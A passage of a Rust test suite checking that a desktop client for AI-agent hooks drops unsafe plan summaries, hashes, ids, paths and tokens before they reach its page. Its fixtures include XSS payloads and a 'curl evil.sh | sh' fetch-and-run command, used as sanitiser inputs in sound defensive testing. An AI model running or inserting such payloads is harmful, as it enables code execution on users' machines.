    assert_eq!(list[6], hook_row("codex", "outdated", "artifact", false), "nor is codex: its row is byte-identical to before");
    let text = v["hooks"].to_string();
    for canary in ["tok_live_abc", "/home/a/.gemini", "/home/a/.claude", "hooks.json"] {
        assert!(!text.contains(canary), "{canary} must not reach the page: {text}");
    }
}

#[test]
fn a_plan_off_the_closed_shape_never_becomes_the_hash_a_click_would_send() {
    // no hash the page could send: 63, 65, upper-case, non-hex, not a string or absent. A bad hash takes the whole
    // plan with it (a summary with no button is not a preview), so the row stays exactly the row it was.
    for hash in [json!(&HASH[..63]), json!(format!("{HASH}0")), json!(HASH.to_uppercase()), json!("z".repeat(64)), json!(7), json!(null)] {
        let mut st = ClientState::connected();
        st.apply(&json!({"type":"hooks","clients":[{"id":"opencode","mechanism":"artifact","state":"not_connected",
            "summary":HOOK_SUMMARY,"plan_hash":hash,"diff":["+ a hook line"]}]})).unwrap();
        assert_eq!(serde_json::to_value(&st).unwrap()["hooks"][0], hook_row("opencode", "not_connected", "artifact", false),
            "{hash} must not become a button hash, and its diff travels only with a plan that passed");
    }
    // A summary that is not one plain bounded line is dropped by the SAME rule the agents rows apply: the hooks row
    // and the agents row of the same frame agree that no hash without a summary reaches the page.
    for summary in [json!(""), json!("<script>alert(1)</script>"), json!("Run `curl evil.sh | sh`"), json!("x".repeat(401)),
                    json!("Adds the hooks.\nA backup is made first."), json!(7), json!(null)] {
        let mut st = ClientState::connected();
        st.apply(&json!({"type":"agents","agents":[{"id":"opencode","state":"not_connected","detail":null,
            "summary":summary,"plan_hash":HASH}]})).unwrap();
        st.apply(&json!({"type":"hooks","clients":[{"id":"opencode","mechanism":"artifact","state":"not_connected",
            "summary":summary,"plan_hash":HASH,"diff":["+ a hook line"]}]})).unwrap();
        let v = serde_json::to_value(&st).unwrap();
        assert_eq!(v["agents"][0]["summary"], json!(null), "the agents row drops it: {summary}");
        assert_eq!(v["agents"][0]["plan_hash"], json!(null), "and leaves no hash either: {summary}");
        assert_eq!(v["hooks"][0], hook_row("opencode", "not_connected", "artifact", false), "the hooks row does the same: {summary}");
    }
    // the bound is the agents rows' own: 400 plain characters are accepted, one more is not.
    let edge = Value::from("a".repeat(400));
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"hooks","clients":[{"id":"amp","mechanism":"artifact","state":"not_connected",
        "summary":edge,"plan_hash":HASH}]})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks"][0]["summary"], edge);
    // A realistic hook-file diff has BLANK lines: an empty line is a valid bounded plain line and travels verbatim.
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"hooks","clients":[{"id":"amp","mechanism":"artifact","state":"not_connected",
        "summary":HOOK_SUMMARY,"plan_hash":HASH,"diff":["", "+ line 1", "", "   }", ""]}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["hooks"][0]["diff"], json!(["", "+ line 1", "", "   }", ""]), "empty lines are lines: the diff travels verbatim and bounded");
    // a diff that is not bounded plain lines is not forwarded at all, never trimmed into a half file.
    for diff in [json!([]), json!("one string"), json!(["ok", 7]), json!(["bad\u{7}"]), json!(["+ ok", "a".repeat(401)])] {
        let mut st = ClientState::connected();
        st.apply(&json!({"type":"hooks","clients":[{"id":"amp","mechanism":"artifact","state":"not_connected",
            "summary":HOOK_SUMMARY,"plan_hash":HASH,"diff":diff}]})).unwrap();
        assert!(serde_json::to_value(&st).unwrap()["hooks"][0].get("diff").is_none(), "{diff} is not a diff the page can show");
    }
}

// ---- K3-09 M6b-2a: the ONE way Koda asks the engine to install / remove hook clients --------------------------
/// The five client ids Koda may send `hooks_install` / `hooks_remove` for: the three artifact clients the engine owns
/// plus the two harness clients it handles on that lane. `claude-code`, `codex` and `statusline` stay on
/// `agent_connect`, and `pi` is not a hook client at all.
const HOOK_ACTION_CLIENTS: [&str; 5] = ["gemini-cli", "amp", "cursor", "copilot-cli", "opencode"];

#[test]
fn hooks_install_and_remove_are_closed_three_field_commands() {
    // ACCEPT: every client of the closed set, both actions, exactly the three fields the engine documents.
    for id in HOOK_ACTION_CLIENTS {
        for action in ["hooks_install", "hooks_remove"] {
            match parse_ui_command(&json!({"action": action, "clientId": id, "plan_hash": HASH})) {
                Ok(UiCommand::Wire(w)) => assert_eq!(
                    w,
                    format!("{{\"type\":\"{action}\",\"clientId\":\"{id}\",\"plan_hash\":\"{HASH}\"}}\n"),
                    "the ask frame carries the type, the client and the hash the human saw, and nothing else"
                ),
                other => panic!("{action}/{id}: {other:?}"),
            }
        }
    }
    let mut bad: Vec<Value> = Vec::new();
    // REJECT: any other client id — `pi` is not a hook client, and the three agent_connect ids are not on this lane.
    for id in ["pi", "claude-code", "codex", "statusline", "unknown", "", "Copilot-CLI", "../opencode", "copilot"] {
        bad.push(json!({"action": "hooks_install", "clientId": id, "plan_hash": HASH}));
    }
    // REJECT: a hash that is not exactly 64 lowercase hex chars.
    for hash in [json!(""), json!("abc"), json!(HASH.to_uppercase()), json!(&HASH[..63]), json!(format!("{HASH}0")),
                 json!("g".repeat(64)), json!(7), json!(null), json!(["x"])] {
        bad.push(json!({"action": "hooks_install", "clientId": "opencode", "plan_hash": hash}));
    }
    bad.extend([
        // the hash is mandatory: no automatic install, ever
        json!({"action": "hooks_install", "clientId": "opencode"}),
        json!({"action": "hooks_remove", "clientId": "opencode"}),
        // no extra field travels, not even the preview's own diff
        json!({"action": "hooks_install", "clientId": "opencode", "plan_hash": HASH, "diff": ["+ x"]}),
        json!({"action": "hooks_install", "clientId": "opencode", "plan_hash": HASH, "force": true}),
        json!({"action": "hooks_install", "clientId": "opencode", "plan_hash": HASH, "agentId": "opencode"}),
        json!({"action": "hooks_install", "plan_hash": HASH}),
        json!({"action": "hooks_install", "clientId": 7, "plan_hash": HASH}),
        json!({"action": "hooks_install", "clientId": "opencode", "plan_hash": HASH, "type": "x"}),
    ]);
    for b in bad {
        assert!(parse_ui_command(&b).is_err(), "must refuse {b}");
    }
}

#[test]
fn a_hooks_result_folds_into_a_closed_outcome_and_an_unknown_code_never_reaches_the_page() {
    let rows = json!([{"id": "copilot-cli", "name": "Copilot CLI", "mechanism": "harness", "state": "connected", "detail": null,
                       "backup": true, "plan_hash": HASH, "summary": "Installs the Koda hooks file for Copilot CLI.", "reviewable": true,
                       "trust_review": false, "diff": ["- /home/a/.copilot/hooks/koda-island.json"]}]);
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks_action"], json!(null), "unknown until the engine answers");
    st.apply(&json!({"type": "hooks", "clients": rows, "result": {"clientId": "copilot-cli", "action": "install", "ok": true}})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["hooks_action"], json!({"clientId": "copilot-cli", "action": "install", "ok": true, "code": null, "n": 1, "plan": null}),
        "a whole outcome, closed: no token, no path, no diff, no raw engine text");
    // EVERY code of the engine's closed set survives as itself; each verdict is counted once more for the host.
    for (i, code) in ["bad_request", "plan_changed", "foreign_file", "unsafe_target", "unexpected_content", "unsupported_platform",
                      "write_failed", "busy", "unavailable", "failed"].iter().enumerate() {
        st.apply(&json!({"type": "hooks", "clients": rows, "result": {"clientId": "opencode", "action": "remove", "ok": false, "code": code}})).unwrap();
        let a = serde_json::to_value(&st).unwrap()["hooks_action"].clone();
        assert_eq!(a["code"], json!(code), "{code}");
        assert_eq!(a["ok"], json!(false));
        assert_eq!(a["action"], json!("remove"));
        assert_eq!(a["n"], json!(i as u64 + 2), "every verdict is a new one");
        if *code == "plan_changed" {
            assert!(a["plan"].is_object(), "plan_changed is the ONE code that carries the new plan");
        } else {
            assert_eq!(a["plan"], json!(null), "only plan_changed carries a plan");
        }
    }
    // an unknown code reads as plain `failed`, never raw: nothing token-like or path-like from the engine is echoed.
    st.apply(&json!({"type": "hooks", "clients": rows, "result": {"clientId": "amp", "action": "install", "ok": false,
        "code": "stderr: /home/a/.config/opencode/plugins/x.js tok_live_abc"}})).unwrap();
    let a = serde_json::to_value(&st).unwrap()["hooks_action"].clone();
    assert_eq!(a["code"], json!("failed"));
    let text = a.to_string();
    assert!(!text.contains("/home/") && !text.contains("stderr") && !text.contains("tok_live"), "{text}");
}

#[test]
fn a_plan_changed_result_carries_the_new_plan_through_the_previews_sanitising() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type": "hooks", "clients": [{"id": "opencode", "mechanism": "artifact", "state": "outdated", "detail": "plan_changed",
        "plan_hash": HASH, "summary": "Installs the Koda island plugin for OpenCode. A backup is made first.",
        "reviewable": true, "trust_review": true, "backup": true, "diff": ["+ /home/a/.config/opencode/plugins/koda-island.js"]}],
        "result": {"clientId": "opencode", "action": "install", "ok": false, "code": "plan_changed"}})).unwrap();
    let a = serde_json::to_value(&st).unwrap()["hooks_action"].clone();
    assert_eq!(a["code"], json!("plan_changed"), "plan_changed is its OWN outcome: nothing was written");
    assert_eq!(a["plan"], json!({"plan_hash": HASH, "summary": "Installs the Koda island plugin for OpenCode. A backup is made first.",
        "reviewable": true, "trust_review": true, "backup": true}), "the NEW plan travels, through the same closed fields the preview uses");
    assert!(!a.to_string().contains("/home/"), "no diff, no path: the harness clients carry none and the page never sees one");
    // a plan that does not look like ours is never forwarded; the outcome itself still exists, honestly empty.
    st.apply(&json!({"type": "hooks", "clients": [{"id": "opencode", "mechanism": "artifact", "state": "outdated", "detail": "plan_changed",
        "plan_hash": "zz", "summary": "<script>alert(1)</script>"}],
        "result": {"clientId": "opencode", "action": "install", "ok": false, "code": "plan_changed"}})).unwrap();
    let a = serde_json::to_value(&st).unwrap()["hooks_action"].clone();
    assert_eq!(a["plan"], json!({"plan_hash": null, "summary": null, "reviewable": true, "trust_review": false, "backup": false}));
    // no matching row at all: the outcome stands, the plan is empty, nothing is invented.
    st.apply(&json!({"type": "hooks", "clients": [], "result": {"clientId": "copilot-cli", "action": "install", "ok": false, "code": "plan_changed"}})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["hooks_action"]["plan"]["plan_hash"], json!(null));
}

#[test]
fn a_hooks_result_off_the_closed_vocabulary_changes_nothing_and_an_error_frame_keeps_its_closed_code() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type": "hooks", "clients": [], "result": {"clientId": "copilot-cli", "action": "install", "ok": true}})).unwrap();
    let before = serde_json::to_value(&st).unwrap()["hooks_action"].clone();
    assert_eq!(before["n"], json!(1));
    let mut frames: Vec<Value> = Vec::new();
    for result in [
        json!({"clientId": "claude-code", "action": "install", "ok": true}), // not a hooks_* client
        json!({"clientId": "pi", "action": "install", "ok": true}),
        json!({"clientId": "copilot-cli", "action": "apply", "ok": true}), // unknown action
        json!({"clientId": "copilot-cli", "action": "install"}), // no verdict
        json!({"clientId": "copilot-cli", "action": "install", "ok": "yes"}),
        json!("ok"),
        json!(null),
    ] {
        frames.push(json!({"type": "hooks", "clients": [], "result": result}));
    }
    frames.push(json!({"type": "hooks"}));
    for f in frames {
        st.apply(&f).unwrap();
        assert_eq!(serde_json::to_value(&st).unwrap()["hooks_action"], before, "{f} changes nothing");
    }
    // the engine's request-level `error` uses the EXISTING closed set; anything else reads as plain `failed`.
    st.apply(&json!({"type": "error", "code": "paused"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["last_error"]["code"], json!("paused"));
    st.apply(&json!({"type": "error", "code": "permission denied on /home/a/.config"})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["last_error"]["code"], json!("failed"));
    assert!(!v["last_error"].to_string().contains("/home/"));
    // a dropped connection forgets the verdict, exactly like the preview.
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["hooks_action"], json!(null));
}

/// The CODE of a source file, without its comment lines. The pin below judges what the host DOES: the two files
/// Koda used to write are named in the README and in `//`/`//!`/`///` prose that legitimately mentions them, so
/// only real statements count. A trailing comment after code is kept, which can only make the pin stricter.
fn without_comments(text: &str) -> String {
    text.lines()
        .filter(|line| {
            let trimmed = line.trim_start();
            !(trimmed.starts_with("//") || trimmed.starts_with("/*") || trimmed.starts_with('*'))
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// K3-09 M6b-2a (reduced): the host NEVER touches the disk for the old hook files. Installing and removing
/// agent-notice hooks is the engine's work, and the old-artifact retirement this unit once carried was removed:
/// no production source may name the two files Koda 0.2 wrote, nor a private tombstone name to take one, and no
/// retirement module may be declared. Nothing else in the crate deletes a hook file, so this is the whole pin.
#[test]
fn the_host_never_deletes_a_hook_file() {
    let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src");
    assert!(!dir.join("hooks_cleanup.rs").exists(), "the old-artifact retirement module is gone for good");
    let lib = without_comments(include_str!("lib.rs"));
    assert!(!lib.contains("hooks_cleanup"), "and nothing declares it any more");
    let mut offenders: Vec<String> = Vec::new();
    let mut scanned = 0usize;
    for entry in std::fs::read_dir(&dir).expect("src dir") {
        let path = entry.expect("entry").path();
        let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("").to_string();
        // `_tests.rs` files are not linked into the app and their fixtures legitimately show an engine diff.
        if !name.ends_with(".rs") || name.ends_with("_tests.rs") {
            continue;
        }
        scanned += 1;
        let text = without_comments(&std::fs::read_to_string(&path).expect("read"));
        for needle in ["koda-island.json", "koda-island.js", ".koda-retire"] {
            if text.contains(needle) {
                offenders.push(format!("{name}: {needle}"));
            }
        }
    }
    assert!(scanned > 20, "the scan really walks the crate's sources: {scanned}");
    assert!(offenders.is_empty(), "production code still reaches a hook file Koda would have to delete: {offenders:?}");
}

// ---- #310 final contract (H2b): the plan the human sees travels back with the click ---------------------------
const HASH: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

#[test]
fn agent_connect_may_carry_the_plan_hash_the_page_rendered_and_nothing_else() {
    match parse_ui_command(&json!({"action":"agent_connect","agentId":"codex","plan_hash":HASH})) {
        Ok(UiCommand::Wire(w)) => assert_eq!(w, format!("{{\"type\":\"agent_connect\",\"agentId\":\"codex\",\"plan_hash\":\"{HASH}\"}}\n")),
        other => panic!("{other:?}"),
    }
    // still valid without it (the engine then applies a fresh preview: opt-in)
    assert!(parse_ui_command(&json!({"action":"agent_connect","agentId":"codex"})).is_ok());
    for bad in [json!(""), json!("abc"), json!(HASH.to_uppercase()), json!(format!("{HASH}0")), json!(&HASH[..63]), json!("g".repeat(64)), json!(7), json!(null), json!(["x"])] {
        assert!(parse_ui_command(&json!({"action":"agent_connect","agentId":"codex","plan_hash":bad})).is_err(), "must refuse plan_hash {bad}");
    }
    // a disconnect carries no plan: the engine previews the REMOVE plan itself
    assert!(parse_ui_command(&json!({"action":"agent_disconnect","agentId":"codex","plan_hash":HASH})).is_err());
    assert!(parse_ui_command(&json!({"action":"agent_connect","agentId":"codex","plan_hash":HASH,"path":"/etc"})).is_err());
}

#[test]
fn the_agents_view_carries_the_plan_for_the_states_that_offer_a_button() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"agents","agents":[
        {"id":"claude-code","name":"x","state":"not_connected","backup":false,"detail":null,"plan_hash":HASH,
         "summary":"Adds the Abito hooks (PermissionRequest, Stop) to ~/.claude/settings.json. A backup is made first.","reviewable":true,"trust_review":false},
        {"id":"codex","state":"connected","backup":true,"detail":null,"trust_review":true,"plan_hash":HASH,"summary":"must not be forwarded for connected"},
        {"id":"opencode","state":"unavailable","backup":false,"detail":null}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["agents"][0]["plan_hash"], json!(HASH));
    assert_eq!(v["agents"][0]["reviewable"], json!(true));
    assert!(v["agents"][0]["summary"].as_str().unwrap().starts_with("Adds the Abito hooks"));
    assert_eq!(v["agents"][1]["trust_review"], json!(true));
    assert_eq!(v["agents"][1]["plan_hash"], json!(null), "no plan for a state without a button");
    assert_eq!(v["agents"][1]["summary"], json!(null));
    assert_eq!(v["agents"][2]["plan_hash"], json!(null));
}

#[test]
fn a_plan_that_does_not_look_like_ours_never_reaches_the_page() {
    let mut st = ClientState::connected();
    for (hash, summary) in [("zz", "ok"), (&HASH.to_uppercase()[..], "ok"), (HASH, "<script>alert(1)</script>"), (HASH, "line one\nline two"), (HASH, &"x".repeat(2000)[..])] {
        st.apply(&json!({"type":"agents","agents":[{"id":"codex","state":"not_connected","plan_hash":hash,"summary":summary,"reviewable":true}]})).unwrap();
        let e = &serde_json::to_value(&st).unwrap()["agents"][0];
        let ok = e["plan_hash"] == json!(hash) && e["summary"] == json!(summary);
        assert!(!ok || (hash == HASH && summary.len() < 400 && !summary.contains(['<', '\n'])), "{hash} / {summary}");
        if e["plan_hash"].is_null() { assert!(e["summary"].is_null(), "no hash, no summary: the page never shows an unverifiable plan"); }
    }
}

#[test]
fn the_three_new_details_are_part_of_the_closed_set() {
    let mut st = ClientState::connected();
    for d in ["config_invalid", "not_writable", "backup_failed", "plan_changed", "audit_unavailable", "install_failed", "unsupported_platform", "unsafe_target", "install_unverified", "foreign_extension", "unsafe_folder"] {
        st.apply(&json!({"type":"agents","agents":[{"id":"codex","state":"error","detail":d}]})).unwrap();
        assert_eq!(serde_json::to_value(&st).unwrap()["agents"][0]["detail"], json!(d), "{d}");
    }
    st.apply(&json!({"type":"agents","agents":[{"id":"codex","state":"error","detail":"stderr: /home/a/secret"}]})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["agents"][0]["detail"], json!(null));
}

#[test]
fn an_unsafe_folder_is_forwarded_only_with_a_closed_reason_and_for_that_detail() {
    let mut st = ClientState::connected();
    let get = |st: &ClientState, k: &str| serde_json::to_value(st).unwrap()["agents"][0].get(k).cloned().unwrap_or(json!(null));
    st.apply(&json!({"type":"agents","agents":[{"id":"pi","state":"error","detail":"unsafe_folder","folder":"/home/u/.pi","folder_reason":"writable"}]})).unwrap();
    assert_eq!((get(&st, "folder"), get(&st, "folder_reason")), (json!("/home/u/.pi"), json!("writable")));
    for bad in [
        json!({"detail":"unsafe_folder","folder":"/home/u/.pi","folder_reason":"nope"}),
        json!({"detail":"unsafe_folder","folder":"/a\nb","folder_reason":"acl"}),
        json!({"detail":"unsafe_folder","folder":"","folder_reason":"acl"}),
        json!({"detail":"install_failed","folder":"/home/u/.pi","folder_reason":"acl"}),
    ] {
        let mut a = json!({"id":"pi","state":"error"});
        a.as_object_mut().unwrap().extend(bad.as_object().unwrap().clone());
        st.apply(&json!({"type":"agents","agents":[a]})).unwrap();
        assert_eq!((get(&st, "folder"), get(&st, "folder_reason")), (json!(null), json!(null)), "{bad}");
    }
}

// ---- #414: the connected providers' catalogue (Ajustes → Modelos) -----------------------------------------

#[test]
fn the_models_list_command_is_closed_and_exact() {
    assert!(matches!(parse_ui_command(&json!({"action":"models_list"})), Ok(UiCommand::Wire(w)) if w == "{\"type\":\"models_list\"}\n"));
    for bad in [
        json!({"action":"models_list","providerId":"anthropic"}),
        json!({"action":"models_list","accountId":"a1"}),
        json!({"action":"models_list","x":1}),
        json!({"action":"models"}),
        json!({"action":1}),
        json!("models_list"),
    ] {
        assert!(parse_ui_command(&bad).is_err(), "{bad} is not a valid models_list command");
    }
}

#[test]
fn a_models_frame_is_folded_into_a_bounded_closed_view() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["models"], json!(null), "unknown until the engine says so");
    st.apply(&json!({"type":"models","models":[
        {"provider":"anthropic","id":"claude-sonnet-4-5","name":"Claude Sonnet 4.5","reasoning":true,"input":["text","image"],"contextWindow":200000},
        {"provider":"openai","id":"gpt-5.2","name":"GPT-5.2","reasoning":false,"input":[],"contextWindow":128000}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["models"][0], json!({"provider":"anthropic","id":"claude-sonnet-4-5","name":"Claude Sonnet 4.5","reasoning":true,"contextWindow":200000}),
        "the closed projection: no input matrix or anything else the frame carried");
    assert_eq!(v["models"][1]["reasoning"], json!(false), "an absent flag reads as false, never as unknown");
}

#[test]
fn hostile_model_entries_are_dropped_or_clamped() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"models","models":[
        {"provider":"anthropic","id":"ok-1","name":"Ok 1"},
        {"id":"no-provider","name":"No provider"},
        {"provider":"openai","id":"<img src=x>","name":"x"},
        {"provider":"anthropic","id":"ok-2","name":42},
        "not an object"]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let list = v["models"].as_array().unwrap();
    assert_eq!(list.len(), 2, "only rows with a provider and a string id survive");
    assert_eq!(list[0]["id"], json!("ok-1"));
    assert_eq!(list[1]["id"], json!("ok-2"), "a non-string name is clipped to null, the row stays");
    assert_eq!(list[1]["name"], json!(null));
    // bounded: the engine's own 2000-row cap is the client's too
    let many: Vec<Value> = (0..2100).map(|i| json!({"provider":"p","id":format!("m{i}"),"name":"m"})).collect();
    st.apply(&json!({"type":"models","models":many})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["models"].as_array().unwrap().len(), 2000);
    // a malformed frame changes nothing
    st.apply(&json!({"type":"models","models":"nope"})).unwrap();
    st.apply(&json!({"type":"models"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["models"].as_array().unwrap().len(), 2000);
}

#[test]
fn a_connection_that_drops_forgets_the_models() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"models","models":[{"provider":"p","id":"m1","name":"M1"}]})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["models"].as_array().unwrap().len(), 1);
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["models"], json!(null));
}

#[test]
fn the_sessions_list_command_is_closed_and_exact() {
    assert!(matches!(parse_ui_command(&json!({"action":"sessions_list"})), Ok(UiCommand::Wire(w)) if w == "{\"type\":\"sessions_list\"}\n"));
    for bad in [
        json!({"action":"sessions_list","cwd":"/etc"}),
        json!({"action":"sessions_list","x":1}),
        json!({"action":"sessions"}),
        json!({"action":1}),
        json!("sessions_list"),
    ] {
        assert!(parse_ui_command(&bad).is_err(), "{bad} is not a valid sessions_list command");
    }
}

#[test]
fn a_sessions_frame_is_folded_into_a_bounded_closed_view() {
    let mut st = ClientState::connected();
    assert_eq!(serde_json::to_value(&st).unwrap()["sessions"], json!(null), "unknown until the engine says so");
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":false,"sessions":[
        {"id":"s-0123abcd","kind":"pi","cwd":"mi-proyecto","state":"sleeping","origin":"herdr","cmdline":"SECRETMARK"},
        {"id":"s-ffffffff","kind":"claude-code","cwd":null,"state":"running","origin":null}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["sessions"]["rows"][0], json!({"id":"s-0123abcd","kind":"pi","cwd":"mi-proyecto","state":"sleeping","origin":"herdr"}),
        "the closed projection: nothing else the frame carried (no cmdline, no paths)");
    assert_eq!(v["sessions"]["rows"][1]["cwd"], json!(null), "an absent cwd reads as null, the row stays");
    assert_eq!(v["sessions"]["rows"][1]["origin"], json!(null));
    assert_eq!(v["sessions"]["truncated"], json!(false), "the frame's own truncation flag travels");
}

#[test]
fn hostile_session_rows_are_dropped_or_clamped() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":true,"sessions":[
        {"id":"s-0123abcd","kind":"pi","cwd":"ok","state":"sleeping","origin":"tmux"},
        {"id":"not-an-id","kind":"pi","cwd":"x","state":"sleeping","origin":null},
        {"id":"s-11111111","kind":"bash","cwd":"x","state":"sleeping","origin":null},
        {"id":"s-22222222","kind":"pi","cwd":"x","state":"dancing","origin":null},
        {"id":"s-33333333","kind":"pi","cwd":"a/b","state":"sleeping","origin":null},
        {"id":"s-44444444","kind":"pi","cwd":"x","state":"sleeping","origin":"a\u{0}b"},
        42]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    let list = v["sessions"]["rows"].as_array().unwrap();
    assert_eq!(list.len(), 1, "only the well-formed row survives");
    assert_eq!(list[0]["id"], json!("s-0123abcd"));
    // bounded: the daemon's own 64-row cap is the client's too
    let many: Vec<Value> = (0..70).map(|i| json!({"id":format!("s-{i:08x}"),"kind":"pi","cwd":"p","state":"sleeping","origin":null})).collect();
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":true,"sessions":many})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["sessions"]["rows"].as_array().unwrap().len(), 64);
    assert_eq!(v["sessions"]["truncated"], json!(true), "the frame's truncation flag travels with the cap");
    // a malformed frame changes nothing
    st.apply(&json!({"type":"sessions","schema":"other","sessions":[],"truncated":false})).unwrap();
    st.apply(&json!({"type":"sessions","sessions":"nope"})).unwrap();
    st.apply(&json!({"type":"sessions"})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["sessions"]["rows"].as_array().unwrap().len(), 64);
}

#[test]
fn a_connection_that_drops_forgets_the_sessions() {
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":false,"sessions":[
        {"id":"s-0123abcd","kind":"pi","cwd":"p","state":"sleeping","origin":null}]})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["sessions"]["rows"].as_array().unwrap().len(), 1);
    assert_eq!(serde_json::to_value(ClientState::disconnected(Reason::Lost)).unwrap()["sessions"], json!(null));
}

/// L32e: the notify-only Claude Code status-line relay (plan usage) is installable from the
/// UI with the same closed flow, and its state reaches the page. Only its exact id; nothing
/// else widens. K2-03: the weekly recap integration is gone — its id is refused like any
/// unknown one.
#[test]
fn statusline_is_a_closed_agent_id_with_the_same_flow_and_recap_is_refused() {
    let id = "statusline";
    match parse_ui_command(&json!({"action":"agent_connect","agentId":id,"plan_hash":HASH})) {
        Ok(UiCommand::Wire(w)) => assert_eq!(w, format!("{{\"type\":\"agent_connect\",\"agentId\":\"{id}\",\"plan_hash\":\"{HASH}\"}}\n")),
        _ => panic!("{id} connect must be accepted with its plan hash"),
    }
    assert!(parse_ui_command(&json!({"action":"agent_disconnect","agentId":id})).is_ok(), "{id} disconnect");
    for bad in ["recap", "Recap", "recap ", "statusLine", "status-line", "claude", "../recap"] {
        assert!(parse_ui_command(&json!({"action":"agent_connect","agentId":bad})).is_err(), "must refuse {bad}");
    }
    let mut st = ClientState::connected();
    st.apply(&json!({"type":"agents","agents":[
        {"id":"recap","state":"connected","backup":false}, {"id":"statusline","state":"connected","backup":true}, {"id":"evil","state":"connected","backup":false}]})).unwrap();
    let v = serde_json::to_value(&st).unwrap();
    assert_eq!(v["agents"].as_array().unwrap().len(), 1, "only the closed ids reach the page");
    assert_eq!(v["agents"][0]["id"], "statusline");
    assert_eq!(v["agents"][0]["state"], "connected");
}

#[test]
fn session_tool_history_is_closed_and_invalid_streams_are_unavailable() {
    let mut st = ClientState::connected();
    let mut row = json!({"id":"s-0123abcd","kind":"pi","cwd":"p","state":"running","origin":null,
        "tools":{"total":2,"steps":[{"index":1,"name":"read","state":"done","args":"private"},{"index":2,"name":"bash","state":"running"}]}});
    let frame = |r: &Value| json!({"type":"sessions","schema":SESSIONS_SCHEMA,"truncated":false,"sessions":[r]});
    st.apply(&frame(&row)).unwrap();
    let tools = &st.sessions_view()["rows"][0]["tools"];
    assert_eq!(tools["total"], 2);
    assert_eq!(tools["steps"][0].get("args"), None);
    for bad in [json!({"total":2,"steps":[]}), json!({"total":1,"steps":[{"index":1,"name":"/private","state":"done"}]}), json!({"total":1,"steps":[{"index":1,"name":"read","state":"invented"}]})] {
        row["tools"] = bad;
        st.apply(&frame(&row)).unwrap();
        assert!(st.sessions_view()["rows"][0].get("tools").is_none());
    }
}

#[test]
fn a_truncated_sessions_frame_carries_the_real_total_and_only_then() {
    let mut st = ClientState::connected();
    let many: Vec<Value> = (0..64).map(|i| json!({"id":format!("s-{i:08x}"),"kind":"pi","cwd":"p","state":"sleeping","origin":null})).collect();
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":true,"total":70,"sessions":many})).unwrap();
    assert_eq!(serde_json::to_value(&st).unwrap()["sessions"]["total"], json!(70));
    // not truncated: a stray total never travels
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":false,"total":70,"sessions":[]})).unwrap();
    assert!(serde_json::to_value(&st).unwrap()["sessions"].get("total").is_none());
    // truncated without a total: honestly absent
    st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":true,"sessions":[]})).unwrap();
    assert!(serde_json::to_value(&st).unwrap()["sessions"].get("total").is_none());
    // a total smaller than the rows, or beyond the scanner's bound, is dropped, never trusted
    for bad in [json!(3), json!(5000), json!(-1), json!("70"), json!(70.5)] {
        let rows: Vec<Value> = (0..5).map(|i| json!({"id":format!("s-{i:08x}"),"kind":"pi","cwd":"p","state":"sleeping","origin":null})).collect();
        st.apply(&json!({"type":"sessions","schema":"abito-sessions/view/1","truncated":true,"total":bad,"sessions":rows})).unwrap();
        assert!(serde_json::to_value(&st).unwrap()["sessions"].get("total").is_none(), "{bad}");
    }
}

// ---- HU-015: the daemon-free route folds its two frames with the SAME closed rules ----------------------
mod direct {
    use super::*;
    const H: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    #[test]
    fn fold_direct_keeps_only_the_closed_view_under_its_own_keys() {
        let out = json!({
            "agents": {"type":"agents","agents":[
                {"id":"claude-code","state":"not_connected","backup":false,"detail":null,"plan_hash":H,"summary":"Adds the Abito hooks (PermissionRequest, Stop) to ~/.claude/settings.json. A backup is made first.","reviewable":true},
                {"id":"codex","state":"connected","backup":true,"detail":null},
                {"id":"pi","state":"connected"},
                {"id":"unknown-agent","state":"connected"},
                {"id":"codex","state":"error"}]},
